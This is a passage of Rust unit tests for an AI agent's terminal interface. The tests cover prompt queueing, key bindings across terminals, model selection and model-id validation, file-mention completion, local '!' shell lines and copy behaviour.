        assert!(
            matches!(cancelled, Outcome::Continue),
            "Esc cancels the edit rather than stopping the turn"
        );
        assert!(view.busy, "the turn was not interrupted");
        assert_eq!(view.queue.iter().collect::<Vec<_>>(), ["held changed"]);
    }

    /// An edit that deletes everything takes the entry back rather than queueing blank
    /// text, and cancelling gives back whatever was being typed before.
    #[test]
    fn erasing_a_queued_prompt_removes_it_and_cancelling_restores_the_draft() {
        let mut view = ViewState::new();
        view.input.insert_str("draft");
        view.enqueue(String::from("held"));
        assert!(view.open_queue());
        assert!(view.begin_queue_edit());
        view.input.clear();
        view.save_queue_edit();
        assert!(!view.has_queued(), "an empty edit is a removal");
        assert_eq!(view.input.text(), "draft");

        view.enqueue(String::from("kept"));
        assert!(view.open_queue());
        assert!(view.begin_queue_edit());
        view.input.insert_str(" discarded");
        view.cancel_queue_edit();
        assert_eq!(view.queue.iter().collect::<Vec<_>>(), ["kept"]);
        assert_eq!(view.input.text(), "draft");
    }

    /// Removing entries keeps the selection on a real one, and the overlay closes when the
    /// list it is showing becomes empty.
    #[test]
    fn removing_queued_prompts_keeps_a_selection_and_closes_an_empty_overlay() {
        let mut view = ViewState::new();
        view.enqueue(String::from("first"));
        view.enqueue(String::from("second"));
        assert!(view.open_queue());
        view.queue_down();
        view.remove_queued();
        assert_eq!(view.queue.iter().collect::<Vec<_>>(), ["first"]);
        assert_eq!(
            view.queue_selection, 0,
            "the selection moved to a real entry"
        );
        view.remove_queued();
        assert!(!view.has_queued());
        assert!(!view.queue_open, "an empty queue has no overlay to show");
    }

    #[test]
    fn shift_enter_starts_a_new_line_and_plain_enter_still_submits() {
        // Shift+Enter only arrives as itself from a terminal that reports modifiers; the
        // point of the test is that when it does, it does the thing a person expects
        // rather than submitting half a prompt.
        let mut view = ViewState::new();
        view.input.insert_str("line");
        assert!(matches!(
            handle_key(key(KeyCode::Enter, KeyModifiers::SHIFT), &mut view),
            Outcome::Continue
        ));
        assert_eq!(view.input.text(), "line\n");

        view.input.insert_str("more");
        assert!(matches!(
            handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view),
            Outcome::Submit(prompt) if prompt == "line\nmore"
        ));
    }

    #[test]
    fn a_line_feed_starts_a_new_line_however_the_terminal_spells_it() {
        // The reported bug: on Ghostty, `Shift+Enter` is bound to "send a newline", so the
        // terminal types a line feed rather than reporting a key. In raw mode crossterm
        // reports a line feed as `Ctrl+J` — which the catch-all arm then inserted as the
        // letter `j`. Both spellings now mean the same thing.
        let mut view = ViewState::new();
        view.input.insert_str("line");
        assert!(matches!(
            handle_key(key(KeyCode::Char('j'), KeyModifiers::CONTROL), &mut view),
            Outcome::Continue
        ));
        assert_eq!(view.input.text(), "line\n");

        // And the kitty encoding of the same key, which some terminals do send.
        let mut kitty = ViewState::new();
        kitty.input.insert_str("line");
        let _ = handle_key(key(KeyCode::Enter, KeyModifiers::SHIFT), &mut kitty);
        assert_eq!(kitty.input.text(), view.input.text());
    }

    #[test]
    fn a_control_binding_works_whatever_case_the_terminal_reports() {
        // Reported by injecting what Caps Lock produces once the keyboard protocol is on:
        // the terminal reports the character its modifier state makes, so `Ctrl+Q` arrives
        // as `Char('Q')` with CONTROL. Matching only lowercase left the interface
        // impossible to quit.
        for character in ['q', 'Q', 'd', 'D'] {
            let mut view = ViewState::new();
            assert!(
                matches!(
                    handle_key(
                        key(KeyCode::Char(character), KeyModifiers::CONTROL),
                        &mut view
                    ),
                    Outcome::Quit
                ),
                "Ctrl+{character} quits"
            );
        }
        for character in ['c', 'C'] {
            let mut view = ViewState::new();
            assert!(
                matches!(
                    handle_key(
                        key(KeyCode::Char(character), KeyModifiers::CONTROL),
                        &mut view
                    ),
                    Outcome::Copy
                ),
                "Ctrl+{character} copies"
            );
        }

        // And the toggles, which were equally dead in the shifted case.
        for character in ['t', 'T'] {
            let mut view = ViewState::new();
            let _ = handle_key(
                key(KeyCode::Char(character), KeyModifiers::CONTROL),
                &mut view,
            );
            assert!(view.collapse_tools, "Ctrl+{character} toggles tools");
        }
        for character in ['e', 'E'] {
            let mut view = ViewState::new();
            let _ = handle_key(
                key(KeyCode::Char(character), KeyModifiers::CONTROL),
                &mut view,
            );
            assert!(view.collapse_reasoning, "Ctrl+{character} toggles thinking");
        }
        for character in ['o', 'O'] {
            let mut view = ViewState::new();
            let _ = handle_key(
                key(KeyCode::Char(character), KeyModifiers::CONTROL),
                &mut view,
            );
            assert_eq!(view.detail, Detail::Full, "Ctrl+{character} is verbose");
        }
        for character in ['j', 'J'] {
            let mut view = ViewState::new();
            let _ = handle_key(
                key(KeyCode::Char(character), KeyModifiers::CONTROL),
                &mut view,
            );
            assert_eq!(view.input.text(), "\n", "Ctrl+{character} starts a line");
        }
    }

    #[test]
    fn a_shifted_character_is_inserted_as_the_terminal_sent_it() {
        // A terminal that reports key modifiers attaches SHIFT to the *characters* those
        // modifiers produce: `?` arrives as `Char('?')` with SHIFT rather than as a bare
        // `?`. That is the shape that breaks a keymap comparing whole key events — a
        // binding written `<?>` stops firing while `Shift-?>` keeps working, which is
        // ratatui/templates#26 — and it is not a problem here, because the handler reads
        // the key *code* and ignores the modifiers when inserting text. The terminal has
        // already decided which character the key produced.
        let mut view = ViewState::new();
        for character in ['!', '@', '#', '?', 'A'] {
            let _ = handle_key(
                key(KeyCode::Char(character), KeyModifiers::SHIFT),
                &mut view,
            );
        }
        assert_eq!(view.input.text(), "!@#?A");
    }

    #[test]
    fn an_unbound_control_key_types_nothing() {
        // The wider half of the same defect. Terminals report control bytes 0x01-0x1A as
        // `Ctrl+<letter>`, so the catch-all arm was typing a letter for every control key
        // the interface did not claim: Ctrl+K inserted `k`, and Ctrl+H inserted `h` for a
        // byte that is also backspace.
        let mut view = ViewState::new();
        for character in ['k', 'h', 'j', 'p', 'z'] {
            let _ = handle_key(
                key(KeyCode::Char(character), KeyModifiers::CONTROL),
                &mut view,
            );
        }
        assert_eq!(view.input.text(), "\n", "only Ctrl+J did anything");

        // The other direction: an unmodified letter is still text, and so is one with Alt,
        // which some keyboards use on the way to producing a character.
        let mut plain = ViewState::new();
        let _ = handle_key(key(KeyCode::Char('k'), KeyModifiers::NONE), &mut plain);
        let _ = handle_key(key(KeyCode::Char('a'), KeyModifiers::ALT), &mut plain);
        assert_eq!(plain.input.text(), "ka");
    }

    #[test]
    fn ctrl_t_and_ctrl_e_toggle_the_summaries() {
        let mut view = ViewState::new();
        assert!(!view.collapse_tools);
        assert!(!view.collapse_reasoning);

        let _ = handle_key(key(KeyCode::Char('t'), KeyModifiers::CONTROL), &mut view);
        assert!(view.collapse_tools, "Ctrl-T summarizes tool runs");
        assert!(!view.collapse_reasoning, "and nothing else");
        // `Ctrl+E`, because `Ctrl+R` is the history search — see
        // `ctrl_r_searches_the_history_it_does_not_toggle_thinking`.
        let _ = handle_key(key(KeyCode::Char('e'), KeyModifiers::CONTROL), &mut view);
        assert!(view.collapse_reasoning, "Ctrl-E summarizes thinking");

        // Both toggles go back off, and the letters alone are still characters.
        let _ = handle_key(key(KeyCode::Char('t'), KeyModifiers::CONTROL), &mut view);
        let _ = handle_key(key(KeyCode::Char('e'), KeyModifiers::CONTROL), &mut view);
        assert!(!view.collapse_tools);
        assert!(!view.collapse_reasoning);
        let _ = handle_key(key(KeyCode::Char('t'), KeyModifiers::NONE), &mut view);
        assert_eq!(view.input.text(), "t", "a bare letter is still text");
    }

    /// `?` opens the key list, and it is still a `?` in a prompt.
    ///
    /// The gate is the whole design of the binding: the composer needs `?` to be a `?`, so
    /// the list only opens when there is nothing being typed.
    #[test]
    fn question_mark_opens_the_key_list_only_on_an_empty_prompt() {
        let mut view = ViewState::new();
        let _ = handle_key(key(KeyCode::Char('?'), KeyModifiers::SHIFT), &mut view);
        assert!(view.help_open, "an empty prompt gives the key to the list");
        assert!(view.input.is_empty(), "and nothing was typed");

        // In a prompt it is the character, whatever modifiers the terminal reported with it.
        let mut typing = ViewState::new();
        typing.input.insert_str("why");
        let _ = handle_key(key(KeyCode::Char('?'), KeyModifiers::SHIFT), &mut typing);
        assert!(!typing.help_open);
        assert_eq!(
            typing.input.text(),
            "why?",
            "in a prompt it is the character"
        );

        // A leading one is typed the same way, because the gate is emptiness rather than
        // position: one other character is enough to make it a prompt. Whitespace is not
        // one — a prompt that is only spaces is still empty — which is the same rule the
        // composer uses everywhere else.
        let mut leading = ViewState::new();
        leading.input.insert('x');
        let _ = handle_key(key(KeyCode::Char('?'), KeyModifiers::SHIFT), &mut leading);
        assert!(!leading.help_open);
        assert_eq!(leading.input.text(), "x?");
    }

    /// The list is modal while it is up: keys that are not its own neither type nor act.
    #[test]
    fn the_key_list_swallows_keys_that_are_not_its_own() {
        let mut view = ViewState::new();
        let _ = handle_key(key(KeyCode::Char('?'), KeyModifiers::SHIFT), &mut view);
        for code in [
            KeyCode::Char('x'),
            KeyCode::Char('d'),
            KeyCode::Char('t'),
            KeyCode::Backspace,
        ] {
            let _ = handle_key(key(code, KeyModifiers::NONE), &mut view);
        }
        assert!(view.input.is_empty(), "no key reached the composer");
        assert!(!view.collapse_tools, "and no key reached a toggle");

        // Up and Down scroll it, which is what makes the whole list reachable on a short
        // terminal.
        let _ = handle_key(key(KeyCode::Down, KeyModifiers::NONE), &mut view);
        assert_eq!(view.help_scroll, 1);
        assert!(view.help_open, "scrolling is not closing");
        let _ = handle_key(key(KeyCode::Up, KeyModifiers::NONE), &mut view);
        assert_eq!(view.help_scroll, 0);
        let _ = handle_key(key(KeyCode::Up, KeyModifiers::NONE), &mut view);
        assert_eq!(view.help_scroll, 0, "and it does not scroll above the top");
    }

    #[test]
    fn the_keys_that_close_the_key_list_are_the_ones_that_leave_a_dialog() {
        for code in [
            KeyCode::Esc,
            KeyCode::Char('?'),
            KeyCode::Char('q'),
            KeyCode::Enter,
        ] {
            let mut view = ViewState::new();
            view.open_help();
            let _ = handle_key(key(code, KeyModifiers::NONE), &mut view);
            assert!(!view.help_open, "{code:?} closes the list");
        }
        let mut view = ViewState::new();
        view.open_help();
        // `Ctrl+C` is the copy key and is routed before the overlay, so it copies without
        // closing: a highlight may well be over the list itself.
        assert!(matches!(
            handle_key(key(KeyCode::Char('c'), KeyModifiers::CONTROL), &mut view),
            Outcome::Copy
        ));
        assert!(view.help_open, "Ctrl-C copies and leaves the list up");

        // And a reader who closes it does not leave with it: the prompt is still there.
        let mut view = ViewState::new();
        view.input.insert_str("a draft");
        let _ = handle_key(key(KeyCode::Char('?'), KeyModifiers::SHIFT), &mut view);
        assert!(!view.help_open, "a prompt means the key is text");
    }

    /// `Alt+P` switches, and the switch sends what it decided to the agent.
    ///
    /// The decision is checked against the list the agent offered, so the two ends agree: the
    /// key asks, this picks, and the agent is told — and would refuse an id it does not offer
    /// if the list here were ever wrong.
    #[test]
    fn the_model_key_cycles_the_list_the_agent_offered() {
        let mut view = ViewState::new();
        view.models = vec![String::from("one"), String::from("two")];
        view.model = Some(String::from("one"));
        let mut source = Scripted::new(Vec::new());

        assert!(matches!(
            handle_key(key(KeyCode::Char('p'), KeyModifiers::ALT), &mut view),
            Outcome::SetModel(None)
        ));
        switch_model(None, &mut source, &mut view);
        assert_eq!(view.model.as_deref(), Some("two"));
        assert_eq!(view.status, "model: two");

        // Wrapping, rather than stopping at the end: the key is a cycle.
        switch_model(None, &mut source, &mut view);
        assert_eq!(view.model.as_deref(), Some("one"));
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[
                Request::SetModel {
                    model: String::from("two")
                },
                Request::SetModel {
                    model: String::from("one")
                },
            ]
        );
    }

    /// A source with nothing to switch — a recording — says so rather than pretending.
    #[test]
    fn a_model_switch_that_cannot_happen_is_said_out_loud() {
        let mut view = ViewState::new();
        let mut source = Scripted::new(Vec::new());
        switch_model(None, &mut source, &mut view);
        assert!(
            view.status.contains("no model to switch to"),
            "{}",
            view.status
        );
        assert!(source.requests.borrow().is_empty(), "nothing was sent");

        // A named model that is not offered is refused here, where the reader is looking, and
        // not sent for the agent to refuse a round trip later.
        view.models = vec![String::from("one")];
        switch_model(Some(String::from("deepseek-chat")), &mut source, &mut view);
        assert!(view.status.contains("no such model"), "{}", view.status);
        assert!(view.status.contains("deepseek-chat"), "{}", view.status);
        assert!(source.requests.borrow().is_empty());
        assert_eq!(view.model, None, "a refused switch changes nothing");
    }

    #[test]
    fn custom_provider_accepts_freeform_models_preserves_effort_and_bounds_model_list() {
        let mut view = ViewState::new();
        let mut source = Scripted::new(Vec::new());

        apply(
            Frame::ProviderChanged {
                provider: String::from("openrouter"),
                plan: String::from("api"),
                models: vec![String::from("openai/gpt-4o"), String::from("qwen/qwen-2.5")],
                model_efforts: vec![nanus_link::protocol::ModelEfforts {
                    model: String::from("openai/gpt-4o"),
                    efforts: vec![
                        EffortState::Minimal,
                        EffortState::Low,
                        EffortState::Medium,
                        EffortState::High,
                    ],
                }],
                model_inputs: Vec::new(),
                allow_custom_models: true,
            },
            &mut view,
        );
        apply(
            Frame::ModelChanged {
                model: String::from("openai/gpt-4o"),
            },
            &mut view,
        );
        apply(
            Frame::EffortChanged {
                state: EffortState::High,
            },
            &mut view,
        );
        assert!(view.allow_custom_models);
        assert_eq!(view.configured_models, 2);
        assert_eq!(view.effort.as_deref(), Some("high"));

        // Invalid free-form ids are refused locally without sending Request::SetModel.
        let oversized = "m".repeat(MAX_MODEL_ID_BYTES.saturating_add(1));
        // A C1 control is one the agent refuses too, so it is refused here rather than drawn as
        // the model in force and then contradicted.
        for bad in [
            "",
            "  ",
            " padded",
            "bad\nid",
            "bad\u{85}id",
            "bad\u{9b}id",
            oversized.as_str(),
        ] {
            switch_model(Some(bad.to_owned()), &mut source, &mut view);
            assert!(view.status.contains("invalid model id"), "{}", view.status);
            assert_eq!(view.model.as_deref(), Some("openai/gpt-4o"), "{bad:?}");
        }
        assert!(source.requests.borrow().is_empty());
        // The other direction: an id outside ASCII that holds no control character is one the
        // agent accepts, so the stricter test must not refuse it.
        assert!(valid_model_id("vendor/modèle-大"));
        assert!(!valid_model_id("vendor/mod\u{85}le"));

        // Valid free-form id sends Request::SetModel and updates view.
        switch_model(
            Some(String::from("anthropic/claude-sonnet-4")),
            &mut source,
            &mut view,
        );
        assert_eq!(view.model.as_deref(), Some("anthropic/claude-sonnet-4"));
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::SetModel {
                model: String::from("anthropic/claude-sonnet-4"),
            }]
        );

        // Agent confirmation adds the free-form id, preserves configured effort steps, and keeps Alt+P working.
        apply(
            Frame::ModelChanged {
                model: String::from("anthropic/claude-sonnet-4"),
            },
            &mut view,
        );
        assert_eq!(
            view.effort_levels,
            vec!["minimal", "low", "medium", "high"],
            "free-form model inherits active instance's configured effort steps"
        );
        assert_eq!(view.effort.as_deref(), Some("high"));
        assert!(view.models.iter().any(|m| m == "anthropic/claude-sonnet-4"));

        // Alt+P cycles cleanly back to the first configured model.
        switch_model(None, &mut source, &mut view);
        assert_eq!(view.model.as_deref(), Some("openai/gpt-4o"));

        // Pushing past MAX_OFFERED_MODELS preserves configured models and evicts oldest dynamic entry.
        for i in 0..70usize {
            apply(
                Frame::ModelChanged {
                    model: format!("dyn/model-{i}"),
                },
                &mut view,
            );
        }
        assert_eq!(view.models.len(), nanus_link::MAX_OFFERED_MODELS);
        assert_eq!(view.models[0], "openai/gpt-4o");
        assert_eq!(view.models[1], "qwen/qwen-2.5");
        assert!(view.models.iter().any(|m| m == "dyn/model-69"));
        assert!(!view.models.iter().any(|m| m == "anthropic/claude-sonnet-4"));
        assert!(!view.model_efforts.contains_key("anthropic/claude-sonnet-4"));
    }

    #[test]
    fn reconnecting_client_preserves_configured_models_boundary_and_stays_bounded() {
        let mut models = vec![String::from("openai/gpt-4o"), String::from("qwen/qwen-2.5")];
        for i in 0..(nanus_link::MAX_OFFERED_MODELS.saturating_sub(2)) {
            models.push(format!("dyn/model-{i}"));
        }
        assert_eq!(models.len(), nanus_link::MAX_OFFERED_MODELS);

        // Reconnecting client that learns configured_models == 2 stays bounded and evicts
        // index 2 (oldest dynamic entry) rather than overflowing to 65.
        let mut reconnected = ViewState::new();
        reconnected.allow_custom_models = true;
        reconnected.models = models.clone();
        reconnected.configured_models = 2;
        apply(
            Frame::ModelChanged {
                model: String::from("dyn/model-70"),
            },
            &mut reconnected,
        );
        assert_eq!(reconnected.models.len(), nanus_link::MAX_OFFERED_MODELS);
        assert_eq!(reconnected.models[0], "openai/gpt-4o");
        assert_eq!(reconnected.models[1], "qwen/qwen-2.5");
        assert_eq!(reconnected.models[2], "dyn/model-1");
        assert_eq!(
            reconnected.models.last().map(String::as_str),
            Some("dyn/model-70")
        );

        // Even if an older server omits configured_models and sends 64 models, clamping keeps
        // view.models strictly within MAX_OFFERED_MODELS rather than growing to 65.
        let mut legacy_peer = ViewState::new();
        legacy_peer.allow_custom_models = true;
        legacy_peer.models = models;
        legacy_peer.configured_models = nanus_link::MAX_OFFERED_MODELS;
        apply(
            Frame::ModelChanged {
                model: String::from("dyn/model-71"),
            },
            &mut legacy_peer,
        );
        assert_eq!(legacy_peer.models.len(), nanus_link::MAX_OFFERED_MODELS);
        assert_eq!(
            legacy_peer.models.last().map(String::as_str),
            Some("dyn/model-71")
        );
    }

    #[test]
    fn a_model_that_is_not_in_the_list_starts_the_cycle_at_the_first() {
        let models = vec![String::from("one"), String::from("two")];
        assert_eq!(next_model(&models, None), Some(String::from("one")));
        assert_eq!(
            next_model(&models, Some("deepseek-chat")),
            Some(String::from("one")),
            "a model the build no longer offers does not leave the key dead"
        );
        assert_eq!(next_model(&[], Some("one")), None);
    }

    /// A bare `/model` opens the selector rather than cycling, `Down` picks another, and `Enter`
    /// asks the agent for it and closes the dialog.
    #[test]
    fn the_model_command_opens_a_selector_and_enter_switches() {
        let mut view = ViewState::new();
        view.models = vec![String::from("one"), String::from("two")];
        view.model = Some(String::from("one"));

        open_model_selector(&mut view);
        assert!(view.model_open, "{}", view.status);
        assert_eq!(view.status, "model: Enter switches, Esc cancels");
        // It opens on the model answering, so Enter is not a surprise move.
        assert_eq!(view.selected_model().as_deref(), Some("one"));

        let _ = handle_key(key(KeyCode::Down, KeyModifiers::NONE), &mut view);
        assert_eq!(view.selected_model().as_deref(), Some("two"));
        let outcome = handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view);
        assert!(!view.model_open, "Enter closes the selector");

        let mut source = Scripted::new(Vec::new());
        let Outcome::SetModel(requested) = outcome else {
            panic!("Enter asks for the selected model");
        };
        assert_eq!(requested.as_deref(), Some("two"));
        switch_model(requested, &mut source, &mut view);
        assert_eq!(view.model.as_deref(), Some("two"));
        assert_eq!(view.status, "model: two");
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::SetModel {
                model: String::from("two")
            }]
        );
    }

    /// A session with nothing to switch to — every recording — says so rather than drawing an
    /// empty selector, and the sentence is the same one a cycle with an empty list gives.
    #[test]
    fn a_session_that_offers_no_model_says_so_instead_of_a_selector() {
        let mut view = ViewState::new();
        open_model_selector(&mut view);
        assert!(!view.model_open, "there is nothing to choose");
        assert!(
            view.status.contains("no model to switch to"),
            "{}",
            view.status
        );
    }

    /// The selector owns the keyboard: a key that is not its own does not reach the composer
    /// behind it, and `Esc` cancels without changing the model in force.
    #[test]
    fn the_model_selector_owns_the_keyboard_and_escape_cancels() {
        let mut view = ViewState::new();
        view.models = vec![String::from("one"), String::from("two")];
        view.model = Some(String::from("one"));
        open_model_selector(&mut view);

        let outcome = handle_key(key(KeyCode::Char('x'), KeyModifiers::NONE), &mut view);
        assert!(matches!(outcome, Outcome::Continue));
        assert!(view.input.is_empty(), "the composer is not taking text");
        assert!(view.model_open, "and the selector stays up");

        let _ = handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view);
        assert!(!view.model_open, "Esc closes it");
        assert_eq!(
            view.model.as_deref(),
            Some("one"),
            "cancelling changes no model"
        );
    }

    /// Wrapping in both directions, and a digit choosing directly: the list is a cycle a reader
    /// can walk past either end, and a shortcut for the one they already know they want.
    #[test]
    fn the_model_selector_wraps_and_the_digits_choose() {
        let mut view = ViewState::new();
        view.models = vec![String::from("one"), String::from("two")];
        view.model = Some(String::from("one"));
        open_model_selector(&mut view);

        let _ = handle_key(key(KeyCode::Up, KeyModifiers::NONE), &mut view);
        assert_eq!(view.selected_model().as_deref(), Some("two"), "wraps up");
        let _ = handle_key(key(KeyCode::Down, KeyModifiers::NONE), &mut view);
        assert_eq!(view.selected_model().as_deref(), Some("one"), "wraps down");
        let _ = handle_key(key(KeyCode::Char('2'), KeyModifiers::NONE), &mut view);
        assert_eq!(view.selected_model().as_deref(), Some("two"));
        // A digit past the end is not a command rather than a wrong selection.
        let _ = handle_key(key(KeyCode::Char('9'), KeyModifiers::NONE), &mut view);
        assert_eq!(view.selected_model().as_deref(), Some("two"));
    }

    /// Typing `@` opens a menu over the files that answer it, and `Tab` puts the file in the text.
    ///
    /// The whole word is replaced, not the part before the caret: a reader who arrowed back into the
    /// middle of a name still gets the file they picked.
    #[test]
    fn a_mention_offers_files_and_tab_completes_them() {
        let dir = tempfile::tempdir().expect("temp dir");
        for path in ["src/main.rs", "src/lib.rs", "docs/readme.md"] {
            let full = dir.path().join(path);
            let parent = full
                .parent()
                .map_or_else(|| dir.path().to_path_buf(), Path::to_path_buf);
            std::fs::create_dir_all(parent).expect("a directory");
            std::fs::write(&full, "").expect("a file");
        }
        let root = dir.path().to_path_buf();
        let mut view = ViewState::new();
        let mut files = None;

        // Nothing typed yet: no menu, because there is no mention.
        refresh_mentions(&mut view, &mut files, root.to_str());
        assert!(!view.mention_open());

        // `@` alone offers the workspace.
        view.input.insert_str("look at @");
        refresh_mentions(&mut view, &mut files, root.to_str());
        assert!(view.mention_open());
        assert_eq!(view.mentions.len(), 3);
        assert!(files.is_some(), "the walk was made");

        // Typing narrows it, and the ranking puts the name before the path.
        view.input.insert_str("main");
        refresh_mentions(&mut view, &mut files, root.to_str());
        assert_eq!(view.mentions, vec![String::from("src/main.rs")]);

        // `Tab` replaces the whole word and closes the menu.
        let outcome = handle_key(key(KeyCode::Tab, KeyModifiers::NONE), &mut view);
        refresh_mentions(&mut view, &mut files, root.to_str());
        assert!(matches!(outcome, Outcome::Continue));
        assert_eq!(view.input.text(), "look at src/main.rs ");
        assert!(
            !view.mention_open(),
            "the menu closes when the word is done"
        );
        assert!(view.status.contains("mention completed"), "{}", view.status);
    }

    /// A file the agent has just written is offered, because the walk is remade each time a mention
    /// starts rather than kept for the session.
    #[test]
    fn a_mention_sees_a_file_that_appeared_since_the_last_one() {
        let dir = tempfile::tempdir().expect("temp dir");
        let root = dir.path().to_path_buf();
        let mut view = ViewState::new();
        let mut files = None;
        refresh_mentions(&mut view, &mut files, root.to_str());
        assert!(!view.mention_open());

        std::fs::write(root.join("new.rs"), "").expect("the agent writes a file");
        view.input.insert_str("@new");
        refresh_mentions(&mut view, &mut files, root.to_str());
        assert_eq!(view.mentions, vec![String::from("new.rs")]);
    }

    /// The keys that are the menu's are only its while it is up: with no menu the arrows browse
    /// history and `Esc` stops the turn.
    #[test]
    fn a_mention_menu_takes_only_its_own_keys() {
        let mut view = ViewState::new();
        view.show_mentions(vec![String::from("a.rs"), String::from("b.rs")]);
        view.input.insert_str("@a");

        // The arrows choose rather than browsing history.
        let _ = handle_key(key(KeyCode::Down, KeyModifiers::NONE), &mut view);
        assert_eq!(view.mention_selection, 1);
        let _ = handle_key(key(KeyCode::Up, KeyModifiers::NONE), &mut view);
        assert_eq!(view.mention_selection, 0);

        // Text still reaches the composer, which is what lets a reader narrow the query.
        let _ = handle_key(key(KeyCode::Char('b'), KeyModifiers::NONE), &mut view);
        assert_eq!(view.input.text(), "@ab");
        assert!(view.mention_open(), "typing does not close the menu");

        // `Esc` closes the menu rather than stopping anything.
        let _ = handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view);
        assert!(!view.mention_open());
        assert_eq!(
            view.input.text(),
            "@ab",
            "closing the menu leaves the word alone"
        );

        // And with the menu closed the arrows are the composer's again.
        let mut plain = ViewState::new();
        plain.input.insert_str("a draft");
        let _ = handle_key(key(KeyCode::Up, KeyModifiers::NONE), &mut plain);
        assert_eq!(plain.mention_selection, 0);
        assert_eq!(plain.input.text(), "a draft");
    }

    /// A `!` line is echoed, run by the interface rather than sent anywhere, and its output is
    /// drawn when it comes back — which is the whole point of the escape: the model never sees it.
    ///
    /// The command is a real child process, and it runs as a task rather than a blocking wait: the
    /// interface's thread also reads the agent's frames.
    #[test]
    fn a_bang_line_runs_in_the_interface_and_is_drawn() {
        // It is the interface's own line, in every mode: no agent is needed to run a shell command,
        // and a reader browsing a recording still has a shell.
        for accepts in [true, false] {
            assert_eq!(
                route_submission(String::from("!echo hi"), accepts),
                Routed::Shell(String::from("echo hi"))
            );
        }
        // A `!` with nothing after it is refused rather than run: an empty shell line is a mistake,
        // and the sentence says what one looks like.
        let Routed::Say(message) = route_submission(String::from("!"), true) else {
            panic!("an empty command is answered rather than run");
        };
        assert!(message.contains("!ls"), "{message}");

        let (status, finished, drawn) = nanus_kernel::runtime::block_on_local(async {
            let (results, mut outcomes) = mpsc::unbounded_channel();
            let mut view = ViewState::new();
            begin_shell(String::from("printf 'hi'"), &results, &mut view);
            let status = view.status.clone();
            let echoed = view
                .transcript
                .entries()
                .last()
                .map(|entry| entry.text().to_owned());
            assert_eq!(
                echoed.as_deref(),
                Some("$ printf 'hi'"),
                "it is echoed first"
            );
            if let Some(outcome) = outcomes.recv().await {
                shell_finished(&outcome, &mut view);
            }
            let drawn = view
                .transcript
                .entries()
                .iter()
                .map(|entry| entry.text().to_owned())
                .collect::<Vec<_>>();
            (status, view.status.clone(), drawn)
        });
        assert_eq!(status, "running: printf 'hi'");
        assert_eq!(finished, "ready");
        assert_eq!(
            drawn,
            vec![String::from("$ printf 'hi'"), String::from("hi")],
            "the echo, then what came back: one entry each"
        );
        assert_eq!(
            drawn.iter().filter(|row| row.contains("$ printf")).count(),
            1,
            "the command is named once, by the echo that was already drawn"
        );
    }

    /// A mention in a session with no workspace, and a mention that matches nothing, both close the
    /// menu rather than offering an empty list.
    #[test]
    fn a_mention_that_cannot_be_answered_offers_nothing() {
        let mut view = ViewState::new();
        let mut files = None;
        view.input.insert_str("@src");
        refresh_mentions(&mut view, &mut files, None);
        assert!(!view.mention_open(), "there is no workspace to look in");
        assert!(files.is_none());

        let dir = tempfile::tempdir().expect("temp dir");
        let mut unmatched = ViewState::new();
        let mut walked = None;
        unmatched.input.insert_str("@nothing-matches-this");
        refresh_mentions(&mut unmatched, &mut walked, dir.path().to_str());
        assert!(!unmatched.mention_open());
    }

    /// `Ctrl+C` copies, and does nothing else, whatever is going on.
    ///
    /// That is the whole design of the key now: it is the key a terminal user reaches for to copy,
    /// and a reader who has highlighted something — an answer, a dialogue, a line of the prompt —
    /// means that text. A turn that is running is not stopped by it, an empty composer is not
    /// cancelled by it, and the interface does not leave because of it; with nothing highlighted it
    /// says so on the status line and the state is exactly as it was.
    #[test]
    fn ctrl_c_always_copies_and_never_stops_or_quits() {
        // Nothing selected and nothing running: no quit, and a status line that says why.
        let mut view = ViewState::new();
        assert!(matches!(
            handle_key(key(KeyCode::Char('c'), KeyModifiers::CONTROL), &mut view),
            Outcome::Copy
        ));
        // A turn running: not asked to stop.
        let mut busy = ViewState::new();
        busy.begin_turn(1);
        assert!(matches!(
            handle_key(key(KeyCode::Char('c'), KeyModifiers::CONTROL), &mut busy),
            Outcome::Copy
        ));
        assert!(busy.busy, "the turn is left alone");
        // A prompt being written: not cancelled, and no `c` typed into it.
        let mut typing = ViewState::new();
        typing.input.insert_str("a draft");
        assert!(matches!(
            handle_key(key(KeyCode::Char('c'), KeyModifiers::CONTROL), &mut typing),
            Outcome::Copy
        ));
        assert_eq!(typing.input.text(), "a draft", "the draft is untouched");
        // And the uppercase spelling, which is what Caps Lock reports.
        let mut shifted = ViewState::new();
        assert!(matches!(
            handle_key(key(KeyCode::Char('C'), KeyModifiers::CONTROL), &mut shifted),
            Outcome::Copy
        ));
    }

    /// `Esc` takes the selection off before it stops anything, which is what makes it safe to press
    /// when a highlight is in the way.
    #[test]
    fn escape_clears_the_selection_before_it_stops_anything() {
        let mut view = ViewState::new();
        view.begin_turn(1);
        view.select_range(crate::view::Place::start(0), crate::view::Place::end(0), 40);
        assert!(matches!(
            handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
        assert!(!view.has_selection(), "the selection went");
        assert!(view.busy, "and the turn did not");
        // The next press is the stop it always was.
        assert!(matches!(
            handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view),
            Outcome::Interrupt
        ));
    }

    /// Shift with a movement key selects; without it, the same keys move the caret and browse history
    /// — which is what keeps the selection a choice rather than a new meaning for the arrows.
    #[test]
    fn shift_with_a_movement_key_selects_and_without_it_does_not() {
        for code in [
            KeyCode::Up,
            KeyCode::Down,
            KeyCode::PageUp,
            KeyCode::PageDown,
        ] {
            let mut view = ViewState::new();
            view.input.insert_str("a draft");
            let _ = handle_key(key(code, KeyModifiers::SHIFT), &mut view);
            assert!(view.has_selection(), "{code:?} with Shift selects");
            assert_eq!(
                view.input.text(),
                "a draft",
                "{code:?} with Shift leaves the prompt alone"
            );

            // Without Shift, the same key is the composer's: it moves the caret or browses history,
            // and the transcript is not selected at all.
            let mut plain = ViewState::new();
            plain.input.insert_str("a draft");
            let _ = handle_key(key(code, KeyModifiers::NONE), &mut plain);
            assert!(!plain.has_selection(), "{code:?} without Shift");
        }

        // Home and End with Shift are the ends of the line the head is on.
        for code in [KeyCode::Home, KeyCode::End] {
            let mut view = ViewState::new();
            let _ = handle_key(key(code, KeyModifiers::SHIFT), &mut view);
